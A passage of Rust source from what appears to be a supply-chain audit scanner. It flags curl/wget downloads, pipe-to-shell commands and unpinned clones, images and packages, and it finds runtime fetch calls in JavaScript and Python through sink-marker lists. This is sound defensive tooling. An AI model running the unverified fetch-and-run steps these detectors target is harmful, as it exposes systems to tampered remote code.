        if line.trim() == trimmed {
            return (i + 1, i + run_line_count);
        }
        if contains_hit.is_none() && line.contains(trimmed) {
            contains_hit = Some(i);
        }
    }
    match contains_hit {
        Some(i) => (i + 1, i + run_line_count),
        None => (0, start),
    }
}

#[derive(Default)]
pub(crate) struct ShellScanState {
    runtime_downloads: Vec<String>,
    wget_config_file_mutated: bool,
    curl_config_file_mutated: bool,
    runtime_gpg_key_imported: bool,
}

impl ShellScanState {
    /// Code outside this shell stream fetched something, and its file writes
    /// cannot be bound to shell paths.
    pub(crate) fn assume_unbound_download(&mut self) {
        if !self
            .runtime_downloads
            .iter()
            .any(|path| path == UNKNOWN_FETCH_OUTPUT)
        {
            self.runtime_downloads
                .push(UNKNOWN_FETCH_OUTPUT.to_string());
        }
    }
}

#[derive(Clone)]
enum RuntimeDirectory {
    Known(String),
    Unknown,
}

struct RuntimeDownloadRecord {
    raw: String,
    canonical: String,
    generation: usize,
}

struct RuntimeVerificationContext {
    index: usize,
    downloads: Vec<String>,
    working_directory: Option<String>,
    trust_gpg_verification: bool,
    generations: HashMap<String, usize>,
}

impl RuntimeDirectory {
    fn from_working_directory(working_directory: Option<&str>) -> Self {
        let directory = working_directory.unwrap_or_default();
        if runtime_path_is_dynamic(directory) {
            Self::Unknown
        } else {
            Self::Known(normalize_runtime_artifact_path(directory))
        }
    }

    fn change(&mut self, directory: &str) {
        if runtime_path_is_dynamic(directory) {
            *self = Self::Unknown;
            return;
        }
        let directory = directory.replace('\\', "/");
        if runtime_path_is_absolute(&directory) {
            *self = Self::Known(normalize_runtime_artifact_path(&directory));
            return;
        }
        let Self::Known(current) = self else {
            return;
        };
        *current = if current.is_empty() {
            normalize_runtime_artifact_path(&directory)
        } else {
            normalize_runtime_artifact_path(&format!("{current}/{directory}"))
        };
    }

    fn resolve(&self, path: &str) -> String {
        if path == UNKNOWN_FETCH_OUTPUT || runtime_path_is_dynamic(path) {
            return UNKNOWN_FETCH_OUTPUT.to_string();
        }
        let Self::Known(directory) = self else {
            return UNKNOWN_FETCH_OUTPUT.to_string();
        };
        let path = path.replace('\\', "/");
        if path.starts_with('/') || directory.is_empty() {
            normalize_runtime_artifact_path(&path)
        } else {
            normalize_runtime_artifact_path(&format!("{directory}/{path}"))
        }
    }

    fn known(&self) -> Option<&str> {
        match self {
            Self::Known(directory) => Some(directory),
            Self::Unknown => None,
        }
    }
}

fn runtime_path_is_dynamic(path: &str) -> bool {
    path.contains(['$', '`', '*', '?', '[']) || path.starts_with('~')
}

fn runtime_path_is_absolute(path: &str) -> bool {
    path.starts_with('/')
        || path
            .as_bytes()
            .get(1)
            .is_some_and(|separator| *separator == b':')
}

fn normalize_runtime_artifact_path(path: &str) -> String {
    let absolute = path.starts_with('/');
    let mut components = Vec::new();
    for component in path.split('/') {
        match component {
            "" | "." => {}
            ".." if components.last().is_some_and(|part| *part != "..") => {
                components.pop();
            }
            ".." if !absolute => components.push(component),
            ".." => {}
            _ => components.push(component),
        }
    }
    let normalized = components.join("/");
    if absolute {
        format!("/{normalized}")
    } else {
        normalized
    }
}

fn propagate_runtime_artifact_transfer(
    source: &str,
    destination: &str,
    working_directory: &RuntimeDirectory,
    artifacts: &mut Vec<String>,
) {
    let source = working_directory.resolve(source);
    let destination = working_directory.resolve(destination);
    let propagated: Vec<String> = if source == UNKNOWN_FETCH_OUTPUT && !artifacts.is_empty() {
        vec![UNKNOWN_FETCH_OUTPUT.to_string()]
    } else {
        let directory_prefix = format!("{source}/");
        let source_artifacts: Vec<&String> = artifacts
            .iter()
            .filter(|artifact| *artifact == &source || artifact.starts_with(&directory_prefix))
            .collect();
        if destination == UNKNOWN_FETCH_OUTPUT && !source_artifacts.is_empty() {
            vec![UNKNOWN_FETCH_OUTPUT.to_string()]
        } else {
            source_artifacts
                .into_iter()
                .filter_map(|artifact| {
                    if artifact == &source {
                        Some(destination.clone())
                    } else {
                        artifact.strip_prefix(&directory_prefix).map(|relative| {
                            normalize_runtime_artifact_path(&format!("{destination}/{relative}"))
                        })
                    }
                })
                .collect()
        }
    };
    for artifact in propagated {
        if !artifacts.contains(&artifact) {
            artifacts.push(artifact);
        }
    }
}

pub fn scan_shell_content(
    content: &str,
    source_file: &str,
    base_line: usize,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
) {
    scan_shell_content_with_state(
        content,
        source_file,
        base_line,
        action_name,
        collector,
        config,
        &mut ShellScanState::default(),
    );
}

pub(crate) fn scan_shell_content_with_state(
    content: &str,
    source_file: &str,
    base_line: usize,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
    state: &mut ShellScanState,
) {
    scan_shell_content_with_state_at(
        content,
        source_file,
        base_line,
        action_name,
        collector,
        config,
        None,
        state,
    );
}

#[allow(clippy::too_many_arguments)]
pub(crate) fn scan_shell_content_with_state_at(
    content: &str,
    source_file: &str,
    base_line: usize,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
    working_directory: Option<&str>,
    state: &mut ShellScanState,
) {
    // All passes scan logical lines — a command split across physical lines
    // with trailing backslashes is one shell command, and scanning the pieces
    // separately would let `curl … \` + `<url>` evade every two-part pattern.
    let logical = join_continuations(content);
    let mut runtime_downloads = state.runtime_downloads.clone();
    let mut runtime_download_records_through_line = Vec::with_capacity(logical.len());
    let mut verification_contexts_through_line = Vec::with_capacity(logical.len());
    let mut wget_config_file_mutated = state.wget_config_file_mutated;
    let mut curl_config_file_mutated = state.curl_config_file_mutated;
    let mut wget_configured = wget_config_file_mutated;
    let mut curl_configured = curl_config_file_mutated;
    let mut runtime_gpg_key_imported = state.runtime_gpg_key_imported;
    let mut runtime_directory = RuntimeDirectory::from_working_directory(working_directory);
    let mut generations = HashMap::new();
    let mut next_generation = 0;
    for (_, line) in &logical {
        let mut line_downloads = Vec::new();
        let mut verification_contexts = Vec::new();
        let mut verification_index = 0;
        wget_config_file_mutated |= mutates_wget_config_file(line);
        curl_config_file_mutated |= mutates_curl_config(line);
        wget_configured |= mutates_wget_config(line);
        curl_configured |= mutates_curl_config(line);
        for event in file_artifact_events(line, wget_configured, curl_configured) {
            match event {
                FileArtifactEvent::ChangeDirectory(directory) => {
                    runtime_directory.change(&directory)
                }
                FileArtifactEvent::UnresolvedDirectory => {
                    runtime_directory = RuntimeDirectory::Unknown
                }
                FileArtifactEvent::Download(target) => {
                    let canonical = runtime_directory.resolve(&target);
                    next_generation += 1;
                    generations.insert(canonical.clone(), next_generation);
                    line_downloads.push(RuntimeDownloadRecord {
                        raw: target,
                        canonical: canonical.clone(),
                        generation: next_generation,
                    });
                    runtime_downloads.push(canonical);
                }
                FileArtifactEvent::Transfer {
                    source,
                    destination,
                } => {
                    let target = runtime_directory.resolve(&destination);
                    generations.retain(|path, _| {
                        target != UNKNOWN_FETCH_OUTPUT
                            && path != &target
                            && !path.starts_with(&format!("{target}/"))
                    });
                    propagate_runtime_artifact_transfer(
                        &source,
                        &destination,
                        &runtime_directory,
                        &mut runtime_downloads,
                    );
                }
                FileArtifactEvent::RuntimeGpgImport(command) => {
                    runtime_gpg_key_imported |= imports_runtime_gpg_key_at(
                        &command,
                        &runtime_downloads,
                        runtime_directory.known(),
                    )
                }
                FileArtifactEvent::Verification => {
                    verification_contexts.push(RuntimeVerificationContext {
                        index: verification_index,
                        downloads: runtime_downloads.clone(),
                        working_directory: runtime_directory.known().map(str::to_string),
                        trust_gpg_verification: !runtime_gpg_key_imported,
                        generations: generations.clone(),
                    });
                    verification_index += 1;
                }
            }
        }
        runtime_download_records_through_line.push(line_downloads);
        verification_contexts_through_line.push(verification_contexts);
    }
    state.runtime_downloads = runtime_downloads;
    state.wget_config_file_mutated = wget_config_file_mutated;
    state.curl_config_file_mutated = curl_config_file_mutated;
    state.runtime_gpg_key_imported = runtime_gpg_key_imported;

    // Pipe-to-shell pass runs first so its findings land before `findings_before`
    // and escape the checksum downgrade loop below.
    let mut pipe_shell_lines: HashSet<usize> = HashSet::new();
    for (li, (start, joined)) in logical.iter().enumerate() {
        if is_shell_comment_line(joined) {
            continue;
        }
        let line_num = base_line + start;
        let before = collector.findings.len();
        check_pipe_patterns(&logical, li, source_file, line_num, action_name, collector);
        if collector.findings.len() > before {
            pipe_shell_lines.insert(line_num);
        }
    }

    let findings_before = collector.findings.len();

    for (li, (start, line)) in logical.iter().enumerate() {
        let line = line.as_str();
        if is_shell_comment_line(line) {
            continue;
        }
        let line_num = base_line + start;
        if pipe_shell_lines.contains(&line_num) {
            continue;
        }

        let before = collector.findings.len();
        check_patterns(
            &SHELL_PATTERNS,
            line,
            source_file,
            line_num,
            action_name,
            collector,
        );
        let shell_matched = collector.findings.len() > before;

        // A `/latest/` URL already triggers the high-severity SH_*_LATEST rule
        // in SHELL_PATTERNS. Running SHELL_URL_PATTERNS on the same line would
        // re-flag it as a medium unversioned URL — duplicate noise.
        if !shell_matched {
            check_url_patterns(
                &SHELL_URL_PATTERNS,
                line,
                source_file,
                line_num,
                action_name,
                collector,
                config,
                before,
            );
        }

        let stages = if INSTALL_COMMAND_RE.is_match(line) {
            nested_stage_words(line, true)
        } else {
            Vec::new()
        };
        let any_stage = |unpinned: fn(&[String]) -> Option<bool>| {
            stages
                .iter()
                .filter_map(|words| unpinned(words))
                .reduce(|left, right| left || right)
        };

        if any_stage(audit_packages::gh_release_unpinned)
            .unwrap_or_else(|| SH_GH_RELEASE_LATEST.is_match(line) && !gh_release_has_tag(line))
        {
            collector.push_finding(AuditFinding::new(
                &audit_patterns::Severity::Medium,
                &audit_patterns::Category::ShellFetch,
                action_name,
                source_file,
                line_num,
                line,
                "gh release download without pinned version",
            ));
        }

        for image in docker_unpinned_images(line) {
            collector.push_finding(AuditFinding::new(
                &audit_patterns::Severity::High,
                &audit_patterns::Category::DockerUnpinned,
                action_name,
                source_file,
                line_num,
                line,
                format!("docker pull/run uses unpinned image `{image}`"),
            ));
        }

        match classify_non_literal_executable(line, config) {
            NonLiteralFetch::Finding => {
                collector.push_finding(AuditFinding::new(
                    &audit_patterns::Severity::Low,
                    &audit_patterns::Category::ShellFetch,
                    action_name,
                    source_file,
                    line_num,
                    line,
                    "curl/wget downloads executable from non-literal source — cannot verify URL version",
                ));
            }
            NonLiteralFetch::ExtraDataFormat => {
                collector.push_allowed(AuditMatch::new(
                    &audit_patterns::Severity::Low,
                    &audit_patterns::Category::ShellFetch,
                    action_name,
                    source_file,
                    line_num,
                    line,
                    REASON_EXTRA_DATA_FORMAT,
                ));
            }
            NonLiteralFetch::None => {}
        }

        if has_unpinned_git_clone(line) {
            if git_clone_has_bound_sha_checkout(&logical, li) {
                collector.push_allowed(AuditMatch::new(
                    &audit_patterns::Severity::Medium,
                    &audit_patterns::Category::ShellFetch,
                    action_name,
                    source_file,
                    line_num,
                    line,
                    "followed by SHA checkout",
                ));
            } else {
                collector.push_finding(AuditFinding::new(
                    &audit_patterns::Severity::Medium,
                    &audit_patterns::Category::ShellFetch,
                    action_name,
                    source_file,
                    line_num,
                    line,
                    "git clone without pinned ref — clones HEAD of default branch",
                ));
            }
        }

        for rule in PKG_RULES {
            if any_stage(rule.unpinned)
                .unwrap_or_else(|| rule.regex.is_match(line) && !(rule.is_pinned)(line))
            {
                push_pkg_finding(rule, line, source_file, line_num, action_name, collector);
            }
        }
    }

    // Suppress saved shell URL fetch findings immediately followed by checksum
    // verification. Pipe-shell and `/latest/` findings are different risk
    // classes and never opt into this downgrade. Offset 0 covers a one-liner
    // `curl -o f … && sha256sum -c …`.
    let mut idx = findings_before;
    while idx < collector.findings.len() {
        let verified = checksum_suppresses_finding(
            &collector.findings[idx],
            &logical,
            base_line,
            &runtime_download_records_through_line,
            &verification_contexts_through_line,
        );
        if verified {
            let finding = collector.findings.remove(idx);
            collector.push_allowed(AuditMatch::from_finding(
                finding,
                "followed by checksum verification",
            ));
        } else {
            idx += 1;
        }
    }
}

fn checksum_suppresses_finding(
    finding: &AuditFinding,
    logical: &[(usize, String)],
    base_line: usize,
    runtime_download_records_through_line: &[Vec<RuntimeDownloadRecord>],
    verification_contexts_through_line: &[Vec<RuntimeVerificationContext>],
) -> bool {
    if finding.finding_kind != Some(audit_patterns::FindingKind::ChecksumSuppressibleShellFetch) {
        return false;
    }
    let Some(finding_line) = finding.line else {
        return false;
    };
    let raw_targets = fetch_output_targets(&finding.pattern_matched);
    if raw_targets.is_empty() {
        return false;
    }
    let rel = finding_line.saturating_sub(base_line);
    logical
        .iter()
        .position(|(start, _)| *start == rel)
        .is_some_and(|li| {
            let Some(targets) =
                canonical_runtime_targets(&raw_targets, &runtime_download_records_through_line[li])
            else {
                return false;
            };
            checksum_within_window(logical, li, &targets, verification_contexts_through_line)
        })
}

fn canonical_runtime_targets(
    raw_targets: &[String],
    records: &[RuntimeDownloadRecord],
) -> Option<Vec<(String, usize)>> {
    let mut targets = Vec::new();
    for raw_target in raw_targets {
        let normalized = normalize_runtime_artifact_path(raw_target);
        let candidates: Vec<_> = records
            .iter()
            .filter(|record| normalize_runtime_artifact_path(&record.raw) == normalized)
            .collect();
        let candidate = candidates.first()?;
        if candidate.canonical == UNKNOWN_FETCH_OUTPUT
            || candidates
                .iter()
                .any(|other| other.canonical != candidate.canonical)
        {
            return None;
        }
        targets.extend(
            candidates
                .into_iter()
                .map(|record| (record.canonical.clone(), record.generation)),
        );
    }
    Some(targets)
}

fn checksum_within_window(
    logical: &[(usize, String)],
    li: usize,
    targets: &[(String, usize)],
    verification_contexts_through_line: &[Vec<RuntimeVerificationContext>],
) -> bool {
    (0..=3).any(|offset| {
        let verify_index = li + offset;
        if verify_index >= logical.len() || is_shell_comment_line(&logical[verify_index].1) {
            return false;
        }
        verification_contexts_through_line[verify_index]
            .iter()
            .any(|context| {
                let mut working_directories = vec![None; context.index + 1];
                working_directories[context.index] = context.working_directory.clone();
                targets.iter().all(|(target, generation)| {
                    context.generations.get(target) == Some(generation)
                        && checksum_verifies_target_with_material_policy_at(
                            &logical[verify_index].1,
                            target,
                            &context.downloads,
                            context.trust_gpg_verification,
                            &working_directories,
                        )
                })
            })
    })
}

/// Lines longer than this are treated as minified and split on `;` before scanning.
const MINIFIED_LINE_THRESHOLD: usize = 500;
const JS_SINK_MARKERS: &[&str] = &[
    "fetch",
    "axios.get",
    "axios.post",
    "got",
    "got.get",
    "got.post",
    "http.get",
    "https.get",
];
const PY_SINK_MARKERS: &[&str] = &["requests.get", "requests.post", "urllib.request.urlopen"];

/// How the calls a language's worker finds are read and reported.
struct FetchLanguage {
    name: &'static str,
    category: audit_patterns::Category,
    /// Text without which a source has no such calls.
    mentions: &'static [&'static str],
    find: fn(&str, &str) -> Reading,
    line_patterns: &'static LazyLock<Vec<Pattern>>,
    url_patterns: &'static LazyLock<Vec<Pattern>>,
    /// Callees the line rules already follow.
    line_sinks: &'static [&'static str],
    /// A call the line rules read, around a URL.
    request: fn(&str) -> String,
    command: &'static str,
}

static JAVASCRIPT_FETCHES: FetchLanguage = FetchLanguage {
    name: "JavaScript",
    category: audit_patterns::Category::JavaScriptFetch,
    mentions: &[
        "curl",
        "wget",
        "fetch",
        "axios",
        "got",
        "http",
        "undici",
        "downloadTool",
        "\\x",
        "\\u",
    ],
    find: crate::audit_javascript::fetches,
    line_patterns: &JS_PATTERNS,
    url_patterns: &JS_URL_PATTERNS,
    line_sinks: JS_SINK_MARKERS,
    request: |url| format!("fetch(\"{url}\")"),
    command: "exec()/spawn() shelling out to curl/wget — runtime fetch bypasses pinning",
};

static PYTHON_FETCHES: FetchLanguage = FetchLanguage {
    name: "Python",
    category: audit_patterns::Category::PythonFetch,
    mentions: &["curl", "wget", "urllib", "requests", "httpx", "\\x", "\\u"],
    find: |_, code| crate::audit_python::fetches(code),
    line_patterns: &PY_PATTERNS,
    url_patterns: &PY_URL_PATTERNS,
    line_sinks: PY_SINK_MARKERS,
    request: |url| format!("requests.get(\"{url}\")"),
    command: "subprocess shelling out to curl/wget — runtime fetch bypasses pinning",
};

type ReadingsByContent = HashMap<[u8; 32], Arc<Reading>>;

/// The calls that fetch in a source, or `None` when it has none or cannot be
/// read. A source is scanned more than once, so recent answers are kept by
/// content.
fn source_fetches(
    language: &FetchLanguage,
    source_file: &str,
    content: &str,
    collector: &mut AuditCollector,
) -> Option<Arc<Reading>> {
    static RECENT: LazyLock<Mutex<ReadingsByContent>> = LazyLock::new(Mutex::default);
    const MAX_RECENT: usize = 256;

    if !language.mentions.iter().any(|text| content.contains(text)) {
        return None;
    }
    let path = source_file
        .rsplit_once(" (")
        .map_or(source_file, |(_, path)| path.trim_end_matches(')'));
    let dialect = path.rsplit_once('.').map_or("", |(_, extension)| extension);
    let mut digest = Sha256::new();
    digest.update(language.name);
    digest.update([0]);
    digest.update(dialect);
    digest.update([0]);
    digest.update(content);
    let key: [u8; 32] = digest.finalize().into();
    let known = RECENT
        .lock()
        .ok()
        .and_then(|recent| recent.get(&key).cloned());
    let reading = known.unwrap_or_else(|| {
        let reading = Arc::new((language.find)(path, content));
        if let Ok(mut recent) = RECENT.lock() {
            if recent.len() >= MAX_RECENT {
                recent.clear();
            }
            recent.insert(key, Arc::clone(&reading));
        }
        reading
    });
    // Whether a source has to parse is for its caller to say.
    collector.unread_source |= match &*reading {
        Reading::Read(fetches) => !fetches.complete,
        Reading::Invalid => false,
        Reading::Failed => true,
    };
    Some(reading)
}

/// `content` with blanks for comments and regular expression literals, whose
/// quotes and brackets open nothing. Lines keep their numbers.
fn without_opaque_text(content: &str, opaque: &[(usize, usize)]) -> String {
    let mut bytes = content.as_bytes().to_vec();
    for &(start, end) in opaque {
        let Some(range) = bytes.get_mut(start..end) else {
            continue;
        };
        let is_pattern = !range.starts_with(b"//") && !range.starts_with(b"/*");
        for byte in range
            .iter_mut()
            .filter(|byte| !matches!(byte, b'\n' | b'\r'))
        {
            *byte = b' ';
        }
        // The literal is still a value.
        if is_pattern && let Some(first) = range.first_mut() {
            *first = b'0';
        }
    }
    String::from_utf8(bytes).unwrap_or_else(|_| content.to_string())
}

/// Reports the calls a worker found, except those the line rules reported
/// since `since`.
#[allow(clippy::too_many_arguments)]
fn report_fetch_calls(
    language: &FetchLanguage,
    fetches: &SourceFetches,
    content: &str,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
    since: usize,
    report_unresolved: bool,
) {
    let line_starts: Vec<usize> = std::iter::once(0)
        .chain(content.match_indices('\n').map(|(index, _)| index + 1))
        .collect();
    let line_findings = collector.findings.len();
    for call in &fetches.calls {
        let (Some(source), Some(callee)) = (
            content.get(call.start..call.end),
            content.get(call.start..call.callee_end),
        ) else {
            continue;
        };
        let line_index = line_starts.partition_point(|start| *start <= call.start) - 1;
        let line_num = line_index + 1;
        let line_length = line_starts
            .get(line_index + 1)
            .map_or(content.len(), |next| *next)
            - line_starts[line_index];
        let first_line = source.lines().next().unwrap_or_default();
        let is_command = matches!(call.kind, FetchKind::Command);
        // The line rules read this call in full.
        if language
            .line_patterns
            .iter()
            .chain(language.url_patterns.iter())
            .any(|pattern| pattern.regex.is_match(first_line))
        {
            continue;
        }
        let excerpt: String = source
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
            .chars()
            .take(200)
            .collect();
        // A minified line holds many calls, so the text tells them apart.
        let reported = |collector: &AuditCollector, severity: &str| {
            collector.findings[since..].iter().any(|finding| {
                finding.line == Some(line_num)
                    && finding.source_file == source_file
                    && finding.description.contains("curl") == is_command
                    && (finding.severity == severity || severity == "medium")
                    && (line_length <= MINIFIED_LINE_THRESHOLD
                        || finding.pattern_matched.contains(&excerpt))
            })
        };
        let finding = |severity: audit_patterns::Severity, description: String| {
            AuditFinding::new(
                &severity,
                &language.category,
                action_name,
                source_file,
                line_num,
                &excerpt,
                description,
            )
        };
        let FetchKind::Request {
            client,
            urls,
            known,
        } = &call.kind
        else {
            if !reported(collector, "high") {
                collector.push_finding(finding(
                    audit_patterns::Severity::High,
                    language.command.to_string(),
                ));
            }
            continue;
        };
        let (literal, unknown): (Vec<&str>, Vec<&str>) = urls
            .iter()
            .map(|url| url.trim())
            .partition(|url| audit_patterns::is_http_url(url));
        if literal.is_empty() {
            if report_unresolved
                && *known
                && unknown.iter().any(|url| url.starts_with(DYNAMIC))
                && !language.line_sinks.contains(&callee)
                && !reported(collector, "medium")
            {
                collector.push_finding(finding(
                    audit_patterns::Severity::Medium,
                    format!(
                        "{} runtime fetch URL is non-literal and could not be verified statically",
                        language.name
                    ),
                ));
            }
            continue;
        }
        let mut verdicts = AuditCollector::new(true);
        for url in literal {
            // Compiled code builds most URLs from its inputs. Only what the
            // written part settles is reported there.
            if url.contains(DYNAMIC)
                && !report_unresolved
                && !audit_patterns::url_is_latest(url)
                && !url_has_version(url)
            {
                continue;
            }
            check_url_patterns(
                language.url_patterns,
                &(language.request)(&url.replace('"', "%22")),
                source_file,
                line_num,
                action_name,
                &mut verdicts,
                config,
                0,
            );
        }
        let worst = verdicts
            .findings
            .iter()
            .position(|finding| finding.severity == "high")
            .or_else(|| (!verdicts.findings.is_empty()).then_some(0));
        if let Some(worst) = worst {
            let mut finding = verdicts.findings.swap_remove(worst);
            if reported(collector, &finding.severity) {
                continue;
            }
            finding.pattern_matched = excerpt;
            if finding.severity != "high" {
                finding.description = format!("{client} external URL without version pinning");
            }
            collector.push_finding(finding);
        } else if !language.line_sinks.contains(&callee)
            && let Some(mut allowed) = verdicts.allowed.into_iter().next()
        {
            allowed.pattern_matched = excerpt;
            collector.push_allowed(allowed);
        }
    }
    if collector.findings.len() > line_findings {
        collector.findings[since..].sort_by_key(|finding| finding.line);
    }
}

struct JavaScriptArrowScope {
    indentation: usize,
    names: HashSet<String>,
    body_started: bool,
    delimiter_depth: usize,
}

pub(crate) fn scan_js_content(
    content: &str,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
) {
    let findings_before = collector.findings.len();
    let mut bindings = HashMap::new();
    let bundled = is_bundled_javascript_source(source_file, content);
    let reading = source_fetches(&JAVASCRIPT_FETCHES, source_file, content, collector);
    let fetches = reading.as_deref().and_then(Reading::fetches);
    let code_only = fetches.map(|fetches| without_opaque_text(content, &fetches.opaque));
    let mut code_lines = code_only.as_deref().map(str::lines);
    let mut in_block_comment = false;
    let mut pending_sink: Option<(String, usize, bool, HashMap<String, String>)> = None;
    let mut parameter_scopes: Vec<(usize, HashSet<String>)> = Vec::new();
    let mut pending_parameter_signature: Option<(String, bool)> = None;
    let mut unbraced_arrow_scopes: Vec<JavaScriptArrowScope> = Vec::new();
    let mut brace_depth = 0usize;
    for (i, line) in content.lines().enumerate() {
        let line_num = i + 1;
        let code = match code_lines.as_mut().and_then(Iterator::next) {
            Some(code) => code.to_string(),
            None => javascript_line_without_comments(line, &mut in_block_comment),
        };
        let indentation = javascript_indentation(line);
        if !code.trim().is_empty() {
            unbraced_arrow_scopes.retain_mut(|scope| {
                let active = !scope.body_started
                    || scope.delimiter_depth > 0
                    || indentation > scope.indentation;
                if active {
                    scope.body_started = true;
                }
                active
            });
        }
        let leading_closes = code
            .trim_start()
            .chars()
            .take_while(|character| *character == '}')
            .count();
        let visible_depth = brace_depth.saturating_sub(leading_closes);
        parameter_scopes.retain(|(depth, _)| *depth <= visible_depth);

        let mut line_parameter_names = javascript_parameter_names(&code);
        let mut continued_parameter_names = HashSet::new();
        if let Some((mut signature, awaiting_body)) = pending_parameter_signature.take() {
            if awaiting_body && code.trim().is_empty() {
                pending_parameter_signature = Some((signature, true));
            } else {
                signature.push(' ');
                signature.push_str(code.trim());
                continued_parameter_names = javascript_parameter_names(&signature);
                line_parameter_names.extend(continued_parameter_names.iter().cloned());
                if !javascript_parameter_signature_complete(&signature) && !awaiting_body {
                    match javascript_parameter_list_trailing(&signature) {
                        Some(trailing) if trailing.trim().is_empty() => {
                            pending_parameter_signature = Some((signature, true));
                        }
                        Some(_) => {}
                        None => pending_parameter_signature = Some((signature, false)),
                    }
                }
            }
        } else if javascript_parameter_signature_may_continue(&code)
            && !javascript_parameter_signature_complete(&code)
        {
            pending_parameter_signature = Some((code.clone(), false));
        }
        if let Some((prefix, pending_line, report_unresolved, pending_bindings)) =
            pending_sink.take()
        {
            if code.trim().is_empty() {
                pending_sink = Some((prefix, pending_line, report_unresolved, pending_bindings));
            } else {
                let joined = format!("{prefix}{}", code.trim_start());
                if sink_waits_for_argument(&joined, JS_SINK_MARKERS) {
                    pending_sink =
                        Some((joined, pending_line, report_unresolved, pending_bindings));
                    advance_javascript_arrow_scopes(&mut unbraced_arrow_scopes, &code);
                    check_javascript_line(
                        line,
                        line_num,
                        source_file,
                        action_name,
                        collector,
                        config,
                    );
                    continue;
                }
                scan_indirect_url_sink(
                    &joined,
                    pending_line,
                    source_file,
                    action_name,
                    collector,
                    config,
                    &pending_bindings,
                    JS_SINK_MARKERS,
                    &JS_URL_PATTERNS,
                    audit_patterns::Category::JavaScriptFetch,
                    "JavaScript",
                    report_unresolved,
                );
                let before = collector.findings.len();
                check_patterns(
                    &JS_PATTERNS,
                    &joined,
                    source_file,
                    pending_line,
                    action_name,
                    collector,
                );
                if collector.findings.len() == before {
                    check_url_patterns(
                        &JS_URL_PATTERNS,
                        &joined,
                        source_file,
                        pending_line,
                        action_name,
                        collector,
                        config,
                        before,
                    );
                }
            }
        }
        for segment in code_segments(&code) {
            for assignment in top_level_comma_segments(segment) {
                update_literal_url_binding(assignment, &mut bindings);
            }
            let mut scoped_bindings = bindings.clone();
            for (_, names) in &parameter_scopes {
                for name in names {
                    scoped_bindings.remove(name);
                }
            }
            for scope in &unbraced_arrow_scopes {
                for name in &scope.names {
                    scoped_bindings.remove(name);
                }
            }
            for name in &continued_parameter_names {
                scoped_bindings.remove(name);
            }
            invalidate_javascript_parameter_bindings(segment, &mut scoped_bindings);
            if sink_waits_for_argument(segment, JS_SINK_MARKERS) {
                pending_sink = Some((
                    segment.to_string(),
                    line_num,
                    !bundled && line.len() <= MINIFIED_LINE_THRESHOLD,
                    scoped_bindings,
                ));
                continue;
            }
            scan_indirect_url_sink(
                segment,
                line_num,
                source_file,
                action_name,
                collector,
                config,
                &scoped_bindings,
                JS_SINK_MARKERS,
                &JS_URL_PATTERNS,
                audit_patterns::Category::JavaScriptFetch,
                "JavaScript",
                !bundled && line.len() <= MINIFIED_LINE_THRESHOLD,
            );
        }

        let next_depth = javascript_brace_depth_after(&code, brace_depth);
        if !line_parameter_names.is_empty() && next_depth > visible_depth {
            parameter_scopes.push((next_depth, line_parameter_names));
        }
        brace_depth = next_depth;
        advance_javascript_arrow_scopes(&mut unbraced_arrow_scopes, &code);
        if let Some(names) = javascript_unbraced_arrow_parameter_names(&code) {
            unbraced_arrow_scopes.push(JavaScriptArrowScope {
                indentation,
                names,
                body_started: false,
                delimiter_depth: 0,
            });
        }

        check_javascript_line(line, line_num, source_file, action_name, collector, config);
    }

    if let Some((pending, pending_line, report_unresolved, pending_bindings)) = pending_sink {
        scan_indirect_url_sink(
            &pending,
            pending_line,
            source_file,
            action_name,
            collector,
            config,
            &pending_bindings,
            JS_SINK_MARKERS,
            &JS_URL_PATTERNS,
            audit_patterns::Category::JavaScriptFetch,
            "JavaScript",
            report_unresolved,
        );
    }
    if let Some(fetches) = fetches {
        report_fetch_calls(
            &JAVASCRIPT_FETCHES,
            fetches,
            content,
            source_file,
            action_name,
            collector,
            config,
            findings_before,
            !bundled,
        );
    }
}

/// The rules that read one line as it is written.
fn check_javascript_line(
    line: &str,
    line_num: usize,
    source_file: &str,
    action_name: &str,
    collector: &mut AuditCollector,
    config: &Config,
) {
    if line.len() > MINIFIED_LINE_THRESHOLD {
        for segment in code_segments(line) {
            let before = collector.findings.len();
            check_patterns(
                &JS_PATTERNS,
                segment,
                source_file,
                line_num,
                action_name,
                collector,
            );
            check_url_patterns(
                &JS_URL_PATTERNS,
                segment,
                source_file,
                line_num,
                action_name,
                collector,
                config,
                before,
            );
        }
    } else {
        let before = collector.findings.len();
        check_patterns(
            &JS_PATTERNS,
            line,
            source_file,
            line_num,
            action_name,
            collector,
        );
        check_url_patterns(
            &JS_URL_PATTERNS,
            line,
            source_file,
            line_num,
            action_name,
            collector,
            config,
            before,
        );
    }
}

fn sink_waits_for_argument(line: &str, markers: &[&str]) -> bool {
    let quotes = JavaScriptQuoteIndex::new(line);
    markers.iter().any(|marker| {
        line.match_indices(marker).any(|(index, _)| {
            sink_argument_start(line, marker, index, &quotes)
                .is_some_and(|start| !sink_first_argument_is_complete(&line[start..]))
        })
    })
}

fn sink_first_argument_is_complete(argument: &str) -> bool {
    let mut quote = None;
    let mut escaped = false;
    let mut parentheses = 0usize;
    let mut brackets = 0usize;
    let mut braces = 0usize;
    for character in argument.chars() {
        if escaped {
            escaped = false;
        } else if quote.is_some() && character == '\\' {
            escaped = true;
        } else if matches!(character, '\'' | '"' | '`') {
            quote = if quote == Some(character) {
                None
            } else {
                quote.or(Some(character))
            };
        } else if quote.is_none() {
            match character {
                '(' => parentheses += 1,
                ')' if parentheses > 0 => parentheses -= 1,
                ')' if brackets == 0 && braces == 0 => return true,
                '[' => brackets += 1,
                ']' => brackets = brackets.saturating_sub(1),
                '{' => braces += 1,
                '}' => braces = braces.saturating_sub(1),
                ',' if parentheses == 0 && brackets == 0 && braces == 0 => return true,
                _ => {}
            }
        }
    }
    false
}

fn javascript_line_without_comments(line: &str, in_block_comment: &mut bool) -> String {
    let mut output = String::with_capacity(line.len());
    let mut characters = line.chars().peekable();
    let mut quote = None;
    let mut escaped = false;
    while let Some(character) = characters.next() {
        if *in_block_comment {
            if character == '*' && characters.peek() == Some(&'/') {
                characters.next();
                *in_block_comment = false;
            }
            continue;
        }
        if let Some(delimiter) = quote {
            output.push(character);
            if escaped {
                escaped = false;
            } else if character == '\\' {
                escaped = true;
